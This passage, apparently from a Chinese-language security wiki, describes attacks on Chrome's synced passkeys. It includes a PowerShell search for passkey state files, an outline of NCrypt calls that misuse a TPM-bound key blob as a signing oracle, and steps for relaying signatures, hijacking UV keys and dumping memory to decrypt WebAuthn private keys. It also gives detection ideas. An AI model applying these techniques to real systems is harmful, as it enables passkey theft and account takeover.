快速排查：

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>绑定 TPM 的密钥 Blob 仍可被滥用为本地签名预言机

如果浏览器将受 TPM 支持的身份密钥导出为 **`NCRYPT_OPAQUE_KEY_BLOB`**，并将该 Blob 存储在用户可访问的状态数据中，恶意软件**无需**提取原始私钥。它只需在**同一台机器**上重新导入该 Blob，并让本地 TPM 对攻击者控制的数据签名：<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

这意味着，**硬件绑定可防止密钥导出到设备之外，但无法阻止受感染终端上同一用户权限下的使用**。

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>实际滥用途径

1. **Pass-ta-key / 设备身份中继**<sup>[[4]](#references)</sup>
   - 枚举 Chrome 的 LevelDB 中的 `WebauthnCredentialSpecifics`。
   - 发起通行密钥登录并获取新的 WebAuthn 挑战。
   - 在受害者的 TPM 上使用窃取的 `wrapped_identity_private_key` blob，对云身份验证器请求绑定进行签名。
   - 将返回的断言转发给信赖方。
   - 当 RP 接受 `userVerification=preferred`，或未能拒绝包含 **`UV=0`** 的断言时，这尤其有价值。
2. **待处理的 UV 密钥劫持**<sup>[[4]](#references)</sup>
   - 删除 `passkey_enclave_state`，或发送有效的已签名 `device/forget` 操作，以强制重新注册。
   - 如果注册后设备处于 **`uv_key_pending`** 状态，则注册由攻击者控制的 UV 公钥。
   - 如果提供方未验证新 UV 密钥的证明 / 安全硬件来源，则攻击者密钥之后生成的签名会被视为 **`UV=1`**。
3. **主密钥 / SDS 恢复窃取**<sup>[[4]](#references)</sup>
   - 强制恢复或重新加入，以便 Chrome 获取同步通行密钥的主密钥。
   - 监视 `passkey_enclave_state` 的重新创建或修改，然后在明文 **安全域密钥 (SDS)** 驻留于内存时转储 Chrome 内存。
   - 使用恢复的 SDS 解密每条 `WebauthnCredentialSpecifics` 记录中的加密字段，并恢复可移植的 WebAuthn 私钥。

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>DFIR / 检测思路

- 监控 `passkey_enclave_state` 的**删除 / 重新创建**。<sup>[[4]](#references)</sup>
- 针对非浏览器进程异常访问 Chrome 的 **`Sync Data\LevelDB`** 发出警报。
- 针对**Chrome 内存转储**或可疑的跨进程内存访问发出警报。
- 调查反复出现的**Google 密码管理器恢复 PIN**提示或意外的重新注册。
- 请记住，同步通行密钥的 WebAuthn **`signCount`** 通常没有参考价值，因为它可能保持不变，因此传统的克隆检测效果有限。
## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Unit 42 – 对多年未被发现、针对高价值行业的行动展开调查](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo：通过 SMTP 进行 Word VBA 宏钓鱼 → hMailServer 凭据解密 → 利用 Veeam CVE-2023-27532 提权至 SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – 深入 Ink Dragon：揭示隐蔽攻击行动的中继网络与内部运作](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – 通行密钥攻防：无密码身份验证中的新型攻击面](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / CNG 密钥存储](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – 黑客攻击 Windows：Microsoft 系统与网络攻击](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Active Directory 数据存储的实际运作方式：深入了解 NTDS.dit（第 1 部分）](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - 远程转储 Lsass 密码](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho 使用 Still 工具包扩充其网络间谍武器库](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – CreateFileW 函数和 `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Robocopy `/B` 备份模式](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Telegram 常见问题 – 终止活动会话](https://telegram.org/faq)
- [14] [Microsoft Learn：远程凭据保护和受限管理员](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn：凭据保护与管理](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - 支持的输入和快速入门](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB：检查点](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC 与 Covert：新型 HTTP/3 驱动的 RAT 瞄准东南亚政府](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
